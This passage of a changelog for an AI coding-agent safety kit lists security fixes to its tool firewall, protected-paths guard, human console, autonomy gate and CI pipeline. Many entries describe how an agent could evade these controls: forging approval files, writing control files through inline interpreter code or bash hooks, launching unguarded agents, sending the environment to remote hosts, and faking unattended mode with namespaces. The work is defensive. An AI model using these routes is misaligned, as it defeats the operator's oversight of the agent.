  `SECURITY.md` now states supported versions, response targets (acknowledgement in 3 working
  days, triage in 14 days, fix targets by severity), scope and safe harbour. `docs/ci-security.md`
  gains the gating matrix, the Scorecard and OSV rationale, the fail-closed, manifest-coverage and
  suppression policies, the allowed-actions bump procedure and a settings table keyed to
  `.github/expected-settings.json`; `docs/supply-chain.md` an update policy; `docs/remote-control.md`
  and `docs/security.md` the SEC-5 (Yes-first) decision record with its compensating controls.
- **`smoke:security-docs`** (`tests/security-docs-smoke.ts`) fails when the controls catalogue
  names a file, test, npm script, workflow job or required check that does not exist (or a check
  `.github/expected-settings.json` does not declare), when a threat-model row names no catalogued
  control, when a security page names a missing path or script or, in the private tree, a file the
  public export does not ship, when a cited settings field is not in the expected-settings file,
  and when `SECURITY.md`, `CONTRIBUTING.md`, `docs/support.md` or `mkdocs.yml` lose their links to
  the security pages.

### Fixed

- **The container entrypoint says when it cannot check `settings.json`.** Without `jq` it skipped
  the pi-mcp-adapter migration silently; it now logs a `WARN:` line, and the readiness check still
  refuses the unmigrated file. The image installs `jq`, so this affects only hosts that run the
  entrypoint outside it (`tests/container-static-smoke.ts`).
- **`smoke:firewall-exec-oracle` passes as root.** bash does not import `PS4` from the environment
  when its effective uid is 0 (CVE-2016-7543), so the `env 'PS4=…' bash -x` entry ran no marker in
  GitLab CI's containers. As root that entry is now classified but not executed, and the test says
  so.

- **A release that changes the scan exceptions can pass `leak-scan`.** The `leak-scan`
  pull-request check reads `packages/core/leak-scan-exceptions.json` from `main` and refuses an
  exceptions change mixed with other files, so a release pull request carrying new exceptions could
  never pass it. Publication now opens an exceptions-only `release/<tag>-exceptions` pull request
  first and stacks the draft release pull request on it, with a "Blocked by" note; `leak-scan` stays
  strict and fails on the release until the exceptions merge with a merge commit and the branch is
  updated from `main`. No branch is ever overwritten. `docs/releasing.md` ("Releases that change
  scan exceptions") and the operator checklist describe the procedure, and `docs/ci-security.md`
  now says its "Blocks a merge" column is the declared ruleset, not what the live one enforces
  (`tests/public-export-smoke.ts`).
- **Continuing a session from the console accepts only a session file.** `sanitizeSpawnConfig`
  checked a resume target only for its type and NUL bytes before it became the value of pi's
  `--session`. It now accepts only an absolute path to a `.jsonl` regular file inside pi's sessions
  directory, after symbolic links are resolved, that does not start with `-`; a caller that names
  no sessions directory cannot resume. No HTTP route passes a caller's path there today
  (`tests/web-ui-spawn-validate-smoke.ts`).
- **`/auto` no longer rewrites a project's `.pi/auto-mode.json`.** It rewrote the file whenever it
  existed, which is repository content (and, through a committed link, could truncate another
  file). It now writes the legacy file only in an operator-set `PI_KIT_AUTO_MODE_STATE_DIR`; a
  project file that selects manual approvals stays in force until you remove it
  (`tests/workspace-symlink-smoke.ts`, `docs/autonomy-gate.md`).
- **The GitLab `secrets-public` scan matches the gitleaks allowlists again.** It ran `gitleaks dir`
  over `public-build` from the repository root, so findings were reported as `public-build/tests/...`
  and the path-anchored allowlists (`^tests/...`) matched none of them; every tag pipeline failed
  there, and with it the export validation and publication jobs. The job now scans from inside
  the export (`cd public-build`, `gitleaks dir --config ../.gitleaks.toml ... .`).
  `smoke:suppression-inventory` checks that every allowlist still matches its files as that job
  reports them, and `smoke:gitlab-ci-structure` pins the layout.
- **Two public tests pass inside the public export.** The suppression inventory listed an inline
  marker in a private file, and the scan-coverage test dropped a private Dependabot directory as
  its mutation, so both failed in the exported tree (GitHub `verify`, GitLab `checks-public`). In
  a public export the inventory now skips entries and allowlist paths for files that are absent
  by design (the private tree still checks them strictly), and the mutation targets a Docker
  manifest the tree has (`smoke:suppression-inventory`, `smoke:scan-coverage`).
- **The release plan fails on an npm registry error instead of planning a first release.** The
  dist-tags lookup in `release.yml` fell back to `{}` on any failure; only npm's not-found answer
  does now (`tests/workflow-policy-smoke.ts` rejects the fallback idiom).
- **The documented runtime dependency set is now the shipped one.** `docs/supply-chain.md`,
  `docs/releasing.md` and `docs/INSTALL.md` said the kit had no runtime dependencies while
  `package.json` ships `quickjs-wasi`; the clean-install smoke now fails when the artefact's
  `dependencies` differ from the list in `docs/supply-chain.md` or are not pinned exactly
  (`tests/clean-install-smoke.ts`).
- **An agent CLI started by absolute path is recognised again.** The identity check skipped the
  name lookup for any command containing `/`, so `/usr/local/bin/pi --no-extensions` and
  `/usr/bin/claude --dangerously-skip-permissions` were rated as unknown programs (medium) instead
  of unguarded agents (high), and a moved `HOME` on such a launch was not seen. A path launch is
  now the same agent as one by name (`tests/firewall-shell-smoke.ts`).
- **Security documentation no longer states controls that are not in place.** `docs/ci-security.md`
  said CodeQL "blocks on code-scanning alerts (branch protection)" and that the release jobs run in
  "the protected `npm` environment"; both are repository settings `.github/expected-settings.json`
  declares, and the page now says so. `docs/supply-chain.md` and `docs/releasing.md` said npm
  installs peer dependencies in pi's clone; pi runs `npm install --omit=dev --legacy-peer-deps`,
  so it does not. `docs/supply-chain.md` had a dated audit heading, `docs/remote-control.md` said
  the firewall did not treat `control.json` as a credential, `docs/ci-security.md` named a test
  the public export does not ship, and `docs/support.md` pointed to an incident section that did
  not exist (`tests/security-docs-smoke.ts`).

### Security

- **Inline interpreter code that mentions agent configuration and can write or exec fails closed.**
  The firewall and `protected-paths` recognised a protected path in inline interpreter code only
  in the spellings the corpus listed, so a path assembled another way could pass both. They now
  apply one shared rule (`packages/core/shared/inline-guard.ts`, generated copies checked by
  `npm run verify`): an interpreter run on inline code (any option, a heredoc, piped input, or no
  script file) whose command text mentions an agent-configuration segment and has any write- or
  exec-capable call is rated high (`inline_agent_config`) and blocked. It may over-block inline
  code that merely mentions agent configuration; read-only code keeps its earlier behaviour. A path
  computed entirely at runtime with no distinctive segment is still not recognised. Rows and
  controls are in `tests/protected-paths-corpus-smoke.ts`.
- **`protected-paths` blocks plain shell commands that mutate a control file.** `touch`,
  `truncate`, `rm`, `unlink`, `chmod`, `chown` and `chgrp` on a protected path (the agent's
  `settings.json`, the workspace `.pi/mcp-adapter.json` and `.pi/.pi-kit.json`, the remote host's
  `devices.json`) passed `protected-paths` although the firewall already rated them high; every
  file operand of those commands is now a write target (the mode, owner and `truncate` size
  operands are skipped), with rows and benign controls in `tests/protected-paths-corpus-smoke.ts`.
- **The security pages state what inline interpreter coverage really is.** `docs/security.md`
  and controls C-04 and C-06 now say that both layers recognise a protected path in inline
  interpreter code only in the literal and common home-relative spellings the corpus tests, list
  paths assembled any other way as a known residual risk that approval prompts and the sandbox and
  container profiles cover, and `docs/future-work.md` records the planned shared fail-closed rule.
- **Inline interpreter code that names a control file through a wrapper or a composed path is
  high.** `python3 -c` writes to `os.path.expanduser("~/.pi/agent/…")` or
  `Path.home()/".pi/agent/…"` were routine, and a Node write to `homedir() + "/.pi/agent/…"` only
  medium, so an agent could plant an extension or append to the remote host's `devices.json` and
  `audit.jsonl` without asking. Inline code in Python, Node, Deno, Bun, Ruby, PHP or Perl that has
  any write-capable call and names a safety-control, operator-authority or console-key path, as a
  literal (wrapped or not) or as the literal tail of a runtime composition (`os.path.join`,
  `Path.home()/…`, `+`, interpolation, a literal after `chdir`), is now high
  (`inline_control_write`), and `protected-paths` blocks it; `deno eval` code is classified as
  inline code. `tests/firewall-shell-smoke.ts` and `tests/protected-paths-corpus-smoke.ts` pin the
  rows and benign controls.
- **An opened repository no longer chooses the installer `/profile` runs.** A committed
  `.pi/.pi-kit.json` with a relative `kitSource`, next to an unfiltered kit entry in
  `.pi/settings.json`, made the first interactive session run that repository's own
  `packages/core/install.ts`, and `/profile` did the same. The kit root now comes from
  `PI_KIT_ROOT`, from a marker `kitSource` that is absolute, resolves through any links outside the
  workspace (the enclosing git work tree) and names the kit in its `package.json`, or else from the
  package the extension was loaded from; any other path `kitSource` is ignored with a warning. The
  marker's other fields are still read as data (`smoke:kit-root-trust`, also run by
  `npm run test:security`; control C-61 in `docs/security-controls.md`).
- **An opened repository no longer chooses the web UI server `/console` and `/remote` start.**
  When no web UI sat beside the extension, web-console and the remote-control host joined a
  committed marker's `kitSource` with `packages/web-ui` and spawned its `server/server.ts` or
  `server/remote-host.ts` unchecked. Both now apply the installer's check (absolute, outside the
  workspace through any links, the kit by package name), from one helper,
  `packages/core/shared/kit-source.ts`, copied into session-helpers, web-console and
  remote-control by `npm run gen:shared`; a refused `kitSource` is reported and never run
  (`smoke:kit-root-trust`).
- **pi-mcp-adapter's global config is a control file.** A write to `<agent
  directory>/mcp-adapter.json` (the MCP servers the next session starts, and their sampling,
  elicitation and install switches) was medium; the firewall now classifies it as a safety-control
  path (high), as it already did the workspace `.pi/mcp-adapter.json`, and `protected-paths` blocks
  it (`tests/protected-paths-corpus-smoke.ts`, `tests/firewall-shell-smoke.ts`).
- **protected-paths blocks writes to the workspace `.pi/mcp-adapter.json`.** pi-mcp-adapter's
  project config chooses the MCP servers the next session in that workspace starts; the firewall
  already rated a write to it high, and protected-paths now blocks it too, by relative, absolute
  and runtime-built name (`tests/protected-paths-smoke.ts`, `tests/protected-paths-corpus-smoke.ts`).
- **Public files no longer cite private security-review IDs.** Comments, tests and docs that named
  a finding of the private review now describe the risk instead, and the blocked-identifier scan
  (the public export and the pre-push hook) refuses an `SR-` finding ID
  (`tests/prepush-scan-smoke.ts`).
- **Public files no longer cite private roadmap item IDs either.** Comments in workflows, scripts
  and tests that named an item of the private roadmap or review by its short ID now say what the
  rule is, and the blocked-identifier scan also refuses an upper-case `R`, `P`, `M` or `D`, a
  hyphen and one or two digits as a whole token (look-alikes such as `P-256`, `SHA-256`,
  `Node-22` and lower-case flags pass; `tests/prepush-scan-smoke.ts`).
- **The firewall's shell parser fails closed on constructs it does not model.** Command text that
  bash runs from inside an arithmetic expression or an array subscript, function definitions and
  calls, `coproc`, brace expansion in a command name, prompt and trap hooks (`PS0`, `PS1`, `PS4`,
  `PROMPT_COMMAND`, `BASH_FUNC_*`, `trap`), callbacks (`mapfile -C`, `complete -C`, `bind -x`),
  `fc`, `source` of standard input, `su -c`, debugger and terminal launchers, and some thirty exec
  wrappers (`pkexec`, `chroot`, `unshare`, `flatpak-spawn`, `uv run`, `mise exec`, …) are now parsed
  into the command they run, or reported as opaque, which never runs without asking. A wrapper
  given an option it does not know is opaque. `tests/firewall-shell-smoke.ts` pins the rows, and the
  new `tests/firewall-exec-oracle-smoke.ts` runs a corpus in real bash and fails when a command bash
  executes is neither a parsed segment nor reported as opaque.
- **An unknown executable is medium, not routine.** A command the classifier has no rule for asks
  (or goes to the judge in auto mode); a short reviewed list of read-only text utilities stays low
  (`tests/firewall-shell-smoke.ts`).
- **Writes to the files pi loads with no trust prompt are safety-control changes.** Everything pi
  loads from the agent directory (extensions, skills, prompts, themes, installed `npm/` and `git/`
  packages, `SYSTEM.md`, `APPEND_SYSTEM.md`, the global context files, `settings.json`,
  `trust.json`), `~/.agents/skills` and a project's `.agents/skills`, and the kit's install marker
  `.pi-kit.json` are high to write, and so is a `git clone` or `git worktree add` whose destination is
  one of them. A clone or worktree outside the workspace is now medium. `tests/firewall-autoload-smoke.ts`
  reads pi's own sources and fails when pi loads from a location the firewall does not cover.
- **The operator-authority files are classified in one list.** The web console token, the remote
  host's `control.json`, `identity.json`, `tls-key.pem`, `devices.json` and `audit.jsonl` (in
  `PI_REMOTE_STATE_DIR` or `<agent dir>/remote-control`), pi's `auth.json` and `models.json`, and the
  remembered approvals are listed in `OPERATOR_AUTHORITY_FILES`: reading a secret one is a credential
  read and writing any is high. `tests/firewall-autoload-smoke.ts` checks each entry against the
  source that writes it and fails on a secret-looking file name in kit source that is not classified.
- **Running another coding agent is identified by what it is, not its name.** `pi`, `claude`,
  `codex`, `gemini`, `aider` and other agent CLIs are recognised through `npx`, `pnpm dlx`, `bunx`,
  a package path or `python -m`, and one started with a moved `HOME`, `XDG_CONFIG_HOME`,
  `PI_CODING_AGENT_DIR` or the agent's own home variable (`CODEX_HOME`), which skips the operator's
  guard configuration, is high
  (`tests/firewall-shell-smoke.ts`).
- **More constructs that make bash run a command are parsed.** A command substitution in the word
  of an unquoted parameter expansion (`${x:-…}`, `${x:=…}`) or in a `case` pattern; a command name
  that an earlier `alias` or `hash -p` in the same command redefined (classified as what bash runs
  instead; an alias value that is not a simple command, and `enable -f`, are opaque); and
  `PS4`/`PROMPT_COMMAND` hook values passed as `env NAME=value` operands. The environment `env` or a
  prefix hands to a shell it starts now stays on the commands that shell runs, so `BASH_ENV` (and
  a safety-setting override) passed that way is rated as documented. A shell function's path
  arguments are checked as writes as well as reads, since the body's positional parameters are not
  bound. `tests/firewall-shell-smoke.ts` pins the rows and the exec oracle corpus covers each class.
- **Operator-authority secrets reached without their exact name are credential reads.** A glob
  that can expand to a secret (`remote-control/*`, `auth.js*`), a directory that holds one read
  recursively, archived, copied or given to a tool such as `grep`, and the home directory read the
  same way, are high; so is inline interpreter code that names any credential or operator-authority
  path, which now uses the classifier's own lists rather than a fixed pattern
  (`tests/firewall-autoload-smoke.ts`, `tests/firewall-shell-smoke.ts`).
- **Inline interpreter code with a literal mutation target is classified by that target.** Ruby
  (`File.write`, `FileUtils`), PHP (`file_put_contents`, `copy`, `symlink`), Perl (`open` with a
  write mode, `unlink`), Node (`copyFileSync`, `symlinkSync`, …) and Python (`shutil`, `os`,
  `pathlib.Path(…).write_text`) calls are writes, copies, links or deletes of the path they name;
  a link to a control file is high, and a Perl mutation through a runtime value is medium
  (`tests/firewall-shell-smoke.ts`, `tests/protected-paths-corpus-smoke.ts`).
- **Updating an autoloaded repository is a safety-control change.** `git pull`, `checkout`,
  `reset`, `merge` and the other working-tree commands in a repository pi autoloads (named with
  `git -C`, `--work-tree` or reached by `cd`) are high, and `cp -l`/`cp -s` of a control file is
  high like `ln` (`tests/firewall-shell-smoke.ts`). `protected-paths` blocks the same updates and
  also clone destinations, `tar -C`, `unzip -d` and `rsync` destinations, relative targets after
  `cd`, hard links and Perl `open` targets (`tests/protected-paths-corpus-smoke.ts`).
- **Environment egress is high.** Printing the environment or a secret-named variable into a
  command that sends to a remote host, and an inline interpreter program that reads the environment
  and opens a network connection, are high; a secret-named variable anywhere in a `curl`-like
  command is medium; an inline program that writes or deletes through a computed name, or fetches a
  URL it builds at runtime, is medium (`tests/firewall-shell-smoke.ts`).
- **A write to a runtime-built path that ends in a control file fails closed.** When the literal
  part after the last expansion names a safety-control or operator-authority file (`$D/.pi/auto-mode.json`),
  the firewall rates the write high and `protected-paths` blocks it; a symbolic link to a control
  file is high too. `protected-paths` now also expands `~`, `$HOME` and `$PI_CODING_AGENT_DIR`,
  extracts literal targets from Node, Python, Ruby, PHP and Perl one-liners (the shared corpus
  covers each language), and protects the agent
  directory's autoload locations and the remote host's state directory. The new
  `tests/protected-paths-corpus-smoke.ts` runs one write corpus against both extensions.
- **A tool's `trace_path` argument is path-checked.** skill-forge's `trace_path` joins the firewall's
  path fields, and `tests/firewall-path-fields-smoke.ts` fails when a kit or pi tool declares a
  path-like parameter the firewall does not check.
- **Human-console answers are authenticated.** The console's `resolved/` files sit in the
  workspace, so a tool call could write an approval for its own request. Every answer now carries
  an HMAC-SHA256 over the request id, the digest of the exact request bytes and the decision, made
  with a key at `<agent directory>/human-console/response.key` (0600 in a 0700 directory, outside
  the workspace). Only the interactive console creates the key; a requester that finds none files
  nothing and says the console must start first. A key or key directory that is a symbolic link, is
  another user's or is open to other users is refused. The firewall treats the key directory as a
  credential for reads (the file, the directory, a glob, a recursive read or `find -exec` under it:
  high) and as a security control for writes (planting, linking, copying or moving it: high).
  Inline interpreter code that builds the key's path at run time is not seen by that rule and stays a
  residual risk.
  The tool firewall,
  `pentest-governance-domain` and `ask_human` delete and audit (`human_console_answer_rejected`)
  an answer that does not verify for their request and keep waiting; an unsafe key makes the
  console unavailable, which fails closed (`tests/human-console-auth-smoke.ts`; the broker,
  firewall and governance smokes now answer with signed files).
- **Unattended mode's contract provenance counts only in the initial user namespace.** The check
  accepted a read-only mount or a foreign owner seen from any namespace, so a process could create
  a user and mount namespace with a read-only bind mount and be treated as unattended on the host;
  comparing namespaces with PID 1's alone was not enough, because a process that also makes a PID
  namespace is PID 1 there. Both proofs now count only when the process is in the initial user
  namespace (the kernel's fixed initial namespace id and the identity uid map); a read-only mount
  also only in PID 1's mount namespace, and a foreign owner never when it is one of the user's
  subordinate ids. Elsewhere the mode fails closed with the reason. A worker under a rootless
  engine (rootless Podman, the runner's default, or rootless Docker) runs in a user namespace its
  user made and so is not unattended: the normal headless rules apply there
  (`tests/firewall-unattended-smoke.ts`, with real `unshare` cases, with and without a PID
  namespace and its own `/proc`, where the kernel allows them). The autonomy boundary probe reports
  whether the worker shares PID 1's namespaces.
- **Linking a phone needs a person at a terminal.** The control secret admits any process of the
  account, so an agent's tool call that read `control.json` could open an offer and approve the
  phone that claimed it. The host now approves only for a control connection whose process has a
  controlling terminal, is in its foreground group and reads a terminal; other approvals are
  refused and audited as `pair_decide_refused`, and every `pair_approved` record names the
  deciding process and the request's address (`tests/remote-host-smoke.ts`,
  `tests/remote-pairing-controls-smoke.ts`).
- **Compensating controls for Yes-first phone pairing, with the default unchanged.** Approve stays
  the first choice (operator decision). Approving now needs the last four characters of the device
  ID, which the terminal hides and the operator types from the phone, and a wrong value rejects;
  a second claim of a claimed code cancels the request and is refused (`offer_contested`); a
  request from outside loopback, LAN and Tailscale ranges carries a warning; each dialog a phone
  answers is audited as `phone_dialog_answer` with device, session, tier and choice, and the
  terminal shows which phone answered (`tests/remote-host-smoke.ts`,
  `tests/remote-control-extension-smoke.ts`).
- **A phone added to `devices.json` without a pairing record is suspended.** At start the host
  compares `devices.json` with `audit.jsonl`; a device with no `pair_approved` record cannot sign
  in, is marked SUSPENDED and is reported (`device_unaudited`) until it is revoked or paired again
  (`tests/remote-host-smoke.ts`).
- **Workspace state writes no longer follow a symbolic link a repository committed.** The kit
  wrote its state under `<workspace>/.pi` (the trace ledger, the firewall audit log, goal,
  task-graph, verdicts, recovery reports, snapshots, context contributions, workflow run files)
  and `AGENTS.md`/`TODO.md` with plain `fs` calls, which follow links, so a cloned repository that
  committed `.pi/trace.jsonl` (or `.pi` itself) as a link could make an ordinary session append to
  or replace a file elsewhere that the user can write. Every such write now goes through one
  helper, `packages/core/shared/safe-fs.ts` (copied into each extension by `npm run gen:shared`,
  drift-checked by `npm run verify`): directories are checked from the workspace root down, the
  file is opened with `O_NOFOLLOW` and must be a regular file the user owns with one link, and a
  whole-file replacement goes through an exclusive temporary file and a rename. ESLint now rejects
  a raw write call in an extension outside a reviewed allowlist (`tests/workspace-symlink-smoke.ts`).
- **The autonomy gate's held-out overlay is copied without following the worker's links.** The
  overlay was applied with `fs.cpSync` over the worker-controlled clone, so a committed link in
  the clone could redirect the copy out of it, and the check's working directory could pass
  through a link. Both are now refused as a gate error (`tests/autonomy-gate-overlay-smoke.ts`).
- **Untrusted regular expressions are checked before use.** A project skill's `re:` trigger and a
  workflow gate pattern are compiled only when the shared safe-regex check accepts them, and a
  skill trigger runs under a 50 ms limit that switches a slow one off for the session. ESLint now
  rejects a non-literal `new RegExp` outside a reviewed allowlist (`tests/skill-routing-smoke.ts`,
  `tests/workflow-smoke.ts`).
- **One secret-redaction table for everything the kit stores.** The memory vault, `/save`, the
  firewall feedback log, autonomy notebooks, workflow run files, role-runner telemetry and mem0
  memories each had their own patterns, with different coverage, and some rules backtracked badly
  on long input. They now share `packages/core/shared/redact.ts`, whose rules are all linear;
  mem0 memories were not redacted at all and now are (`tests/redaction-corpus-smoke.ts`,
  `tests/memory-mem0-smoke.ts`).
- **Profile restores never leave a world-readable file.** The rollback wrote its temporary file
  with the process umask before setting the snapshot's mode, so a restored `.env` could briefly be
  readable by others, and the predictable temporary name could be planted. It is now created
  exclusively with mode 0600 under a random name (`tests/profile-transaction-smoke.ts`).
- **branch-lab worktrees live in a per-user directory.** They were created under a shared
  `<temp>/pi-branch-lab`, which another local user could create first. They now live under
  `<temp>/pi-kit-<uid>` (mode 0700; a link or another user's directory is refused)
  (`tests/branch-lab-smoke.ts`).
- **Credentials are not sent over plain HTTP by default.** mem0 refuses to send `MEM0_API_KEY` over
  `http://` to a non-loopback host unless `MEM0_ALLOW_INSECURE_HTTP=1`, and caps responses at
  4 MiB (`tests/memory-mem0-smoke.ts`). The role-runner refuses an `http://` LiteLLM URL other than
  loopback or an in-cluster `*.svc` service, and any URL with embedded credentials, unless
  `--allow-insecure-http` or `PI_LITELLM_ALLOW_INSECURE_HTTP=1`, and caps responses at 8 MiB.
- **tool-capture records are built on a null prototype**, so a captured field named `__proto__`
  round-trips as data instead of changing the record's prototype (`tests/tool-capture-smoke.ts`).
- **Publication reads the tagged commit's Git objects, not the runner's working tree.** GitLab
  extracts the artefacts of needed jobs into the checkout before a job's script runs, and the
  publish job only compared `HEAD` with `CI_COMMIT_SHA`, which cannot see a modified tracked file,
  so an artefact from the general runner pool could change the files the protected job re-derived
  and published, including the publisher itself. `publish-github` now takes a fresh clone, fetches
  only `build-public`'s artefact, and refuses a checkout with any tracked file changed or any path
  beside `public-build/` in git-only commands before repository code runs; `publish.ts` repeats the
  check and, like `build-public`, exports with `exportTree(..., { commit })`, which reads every
  byte and mode from the commit (`smoke:public-export`, `smoke:gitlab-ci-structure`).
- **The pull-request leak scan applies the pre-push hook's rules.** The `leak-scan` job ran with
  `--pending-from HEAD`, which passed a match admitted only by an exception the same pull request
  added and switched off the rule against an exceptions change mixed with other files, so a push
  made with `--no-verify` could add an identifier and its own exception and pass the required
  check. Both now fail; `--pending-from` only names which findings the new exception would admit.
  New exceptions land in their own pull request first (`smoke:prepush-scan`).
- **The leak scan blocks Windows home paths in any letter case, and SSH2 private-key headers.**
  The drive-letter form was matched case-sensitively, so a lower- or upper-case path passed
  (`smoke:prepush-scan`).
- **The per-lockfile audit loops cannot pass over nothing.** `lockfile-check --list` exited 0
  when it found no lockfile, and the loops in `security.yml` and the GitLab `dependencies` job
  ignored the exit status of the command substitution. `--list` now fails when it finds none, and
  both loops capture the list with a checked assignment first (`smoke:lockfile-check`,
  `smoke:scan-coverage`, `smoke:gitlab-ci-structure`).
- **Both pipeline policy tests reject every common fail-open idiom.** They caught `|| true`,
  `|| :` and `allow_failure: true` only; they now also reject `|| exit 0`, `|| echo`, `set +e`
  and `allow_failure` with `exit_codes:`, from one shared list (`tests/ci-fail-open.ts`,
  `smoke:workflow-policy`, `smoke:gitlab-ci-structure`).
- **The ledger validator can check against an anchor kept outside the data root.**
  `scripts/validate-ledgers.py --write-anchor` records each ledger's head and `--anchor` fails a
  ledger whose anchored records were rewritten (even with a recomputed chain), truncated or
  deleted; the docs now say the chain alone detects accidents, not deliberate tampering
  (`tests/ledger-anchor-smoke.ts`).
- **Companion installs run with npm lifecycle scripts off and are integrity-checked.** Companion
  installs (`packages/core/sources.json`) run with `npm_config_ignore_scripts=true`, and the
  installer checks the integrity npm recorded for each companion against the sha512 pinned in
  `sources.json`; a difference removes the package and fails the install
  (`tests/companion-integrity-smoke.ts`).
- **The autonomy image installs pi from a committed lockfile, and the helper installs the kit's pi
  version.** The image ran `npm install -g @earendil-works/pi-coding-agent@1.4.0` (pi 1.x ships no
  shrinkwrap, so its dependencies floated); it now runs `npm ci --ignore-scripts` from
  `packages/autonomy/image/tools/package-lock.json` and fails when the locked pi is not `PI_VERSION`.
  The language tools stay pinned global installs: locking them surfaces two advisories with no
  upstream fix yet (zod 3.25.76 in bash-language-server, katex 0.16 in markdownlint's math extension).
  `pi-kit-helper.sh update-pi` and `pi-kit-helper.ps1 update-pi` ran an unpinned
  `npm install -g @earendil-works/pi-coding-agent` with install scripts; they now install the exact
  `devDependencies` pin with `--ignore-scripts`, and refuse when the pin is not exact
  (`tests/helper-smoke.ts`).
- **The container image installs pi and pi-mcp-adapter from a committed lockfile, and the adapter
  config cannot be changed from inside the container.** pi was installed with `npm install -g`
  (transitive versions floating), and pi fetched `npm:pi-mcp-adapter@6.0.0` into the writable agent
  directory at first start with no lockfile. Both now come from `packages/container/tools/package-lock.json`
  with `npm ci --omit=dev --ignore-scripts` at build time, owned by root, and the overlay registers
  the adapter by its path in the image. The entrypoint replaces `mcp-adapter.json` with the image's
  copy at every start (an edited copy is kept as `.replaced`, with a warning) and points an older
  `settings.json` at the baked adapter; `validate-runtime-readiness.py` fails while the live copy
  differs; `validate-pentest-env.sh` fails when the Dockerfile, manifest and lockfile pins disagree
  (`tests/container-static-smoke.ts`).
- **A release-mode container build verifies the kit commit.** It cloned `--branch "$PI_KIT_REF"`
  (default `main`) with no check of what arrived, and its `|| (echo ...; exit 1)` guards exited only a
  subshell, so a failed check did not fail the build. `BUILD_MODE=release` now requires
  `PI_KIT_SHA` (a full commit id; `scripts/build.sh --sha`) and fails unless the clone is that commit,
  and every guard stops the build.
- **The Qdrant compose service is no longer published unauthenticated on every interface.** Its port
  mapping named no host IP and no API key was set. It now binds `127.0.0.1`, requires
  `QDRANT_API_KEY` (compose refuses to start without it; Qdrant answers `401` without the key), and
  runs the pinned `-unprivileged` image as uid 1000 with every capability dropped and
  `no-new-privileges`. A volume created by the root-run image needs a one-off `chown`
  (`docs/INSTALL.md`).
- **Every compose file is checked against one policy.** `tests/compose-policy-smoke.ts` refuses a port
  mapping without a loopback host IP, a published service that requires no credential (unless
  exempted with a reason), a missing `cap_drop: [ALL]` or `no-new-privileges`, privileged services,
  host namespaces and engine-socket mounts. The `pi-agent` health port now binds `127.0.0.1`.
- **The container's engagement files are read-only to the agent.** Scope, rules of engagement and
  tool policy are mounted read-only at `/workspace/engagement` from `PI_ENGAGEMENT_DIR`, a host
  directory outside the data root (`tests/compose-policy-smoke.ts`). The container's network is still
  not scope-limited; `packages/container/README.md` says so.
- **The autonomy runtime re-checks the image at the last containment check.** `containment.ts`
  declared an `allowedImages` option but never used it, so service images were checked only when the
  contract was parsed. Every `run` the supervisor executes is now refused unless its image is the
  worker image or one of the contract's `permissions.network.serviceImages`
  (`tests/autonomy-boundary-smoke.ts`).
- **`build-image.sh` defaults `--kit-ref` to the checkout's release tag.** It defaulted to
  `v0.2.4-beta.0`, so a build without the flag baked an older firewall and containment than the
  checkout. The default is now `v<package.json version>`, `--print-kit-ref` prints it, and a ref
  missing from the clone stops before the engine is called (`tests/autonomy-build-image-smoke.ts`).
- **The self-improve merge review no longer judges a cycle by inputs the cycle wrote.** The review
  read `autonomy/CHARTER.md` from the cycle's own commit, which the worker can edit, and clipped
  diffs over 60,000 characters to their start and end, so a change in the middle went unseen. The
  charter now comes from the integration head the cycle started from; a diff over the budget is not
  merged; and a cycle that changes the charter, a path in the new
  `templateOptions.integration.controlPaths` or the `scripts` of any `package.json` is not merged
  without asking the model, unless `templateOptions.integration.allowControlChanges` is `true`. The
  review prompt lists changed tests and check definitions and says the report, commits and diff are
  data, not instructions (`tests/autonomy-review-inputs-smoke.ts`).
- **A merge-review diff the host cannot read in full is rejected, not treated as empty.** The
  over-budget check read the diff through a git call that returned an empty string on any failure,
  so a diff larger than git's 64 MiB output cap, or one that timed out, measured 0 characters: with
  the review off the cycle merged as "checks passed", and with it on the reviewer saw an empty
  diff. The diff is now read with an output cap of four bytes per budget character; output over
  the cap is rejected as over budget, and any other git failure or timeout is rejected as
  unreadable, with the review on or off (`tests/autonomy-review-inputs-smoke.ts`).
- **Package-manager configuration is a built-in merge control path.** `package.json` scripts were
  control paths because the gate runs them, but a cycle could add a repository-level `.npmrc`
  (or Yarn, pnpm or Bun configuration) that changes the shell or node options of every `npm run`
  the gate makes, and no rule or reviewer listing covered it. `.npmrc`, `.yarnrc`, `.yarnrc.yml`,
  `.yarn/plugins/`, `.yarn/releases/`, `.pnpmfile.*`, `pnpm-workspace.yaml` and `bunfig.toml`, at
  any depth, are now control paths without any `controlPaths` entry. The reviewer's host-built
  list of critical files now also names package-manager configuration, `package.json` files,
  `check-all*` and `gate.sh` files, and the files the root and changed `package.json` scripts name
  (`tests/autonomy-review-inputs-smoke.ts`).
- **secret-guard loads in the balanced and autonomous profiles, and every profile must cover the
  mandatory protections.** `secret-guard` is one of the three mandatory protections the delegation
  guard and the overrides check name, yet it shipped in no profile. It now loads in `balanced` and
  `autonomous` (manifest status `beta`). `npm run profile:check` fails a profile that does not load
  `tool-firewall`, `secret-guard` and `protected-paths` unless `packages/core/lib/protection-coverage.ts`
  records why; the other five profiles record that secret-guard refuses every write to a path
  containing `secret` or `credentials` (`tests/profile-protections-smoke.ts`).
- **pi's undici moves from 8.10.2 to 8.12.3, in the repository and in both images.**
  `@earendil-works/pi-coding-agent` 1.4.0 pins undici 8.10.2 exactly, which is affected by
  GHSA-xjj6-f33q-929c, GHSA-4qv8-2p9j-2685 and GHSA-f72v-6w45-q472 (fixed in 8.12.2). An npm
  `overrides` entry raises it to 8.12.3 in the root `package.json`, in the autonomy image's
  `image/tools/package.json` and, scoped to pi, in the container's `tools/package.json`, where
  pi-mcp-adapter keeps its own undici 6.29.1. Both images already install from these lockfiles
  with `npm ci`, so the override reaches them. npm audit and OSV now report nothing for any
  lockfile.

## [0.2.4-beta.7]

### Fixed

- **Dependency review accepts `json-schema-typed` 8.0.2.** The GitHub `dependency-review` job
  failed the v0.2.4-beta.6 pull request because GitHub detects this package's licence as
  "BSD-2-Clause AND JSON". Its code is BSD-2-Clause; the JSON licence match comes from the IETF
  JSON Schema description text it bundles. It reaches the container's memory and governance MCP
  servers through `@modelcontextprotocol/sdk` 1.32.1. `security.yml` now allows that one package
  at that one version (`allow-dependencies-licenses`); the licence allow list is unchanged.

## [0.2.4-beta.6]

### Added

- **A code of conduct.** `CODE_OF_CONDUCT.md` adopts the Contributor Covenant 2.1, with a private
  reporting route that matches `SECURITY.md`; `CONTRIBUTING.md` links it. Nothing tests it.

### Changed

- **The suite is tested against pi 1.4.0.** The `pi-ai`, `pi-coding-agent` and `pi-tui` dev
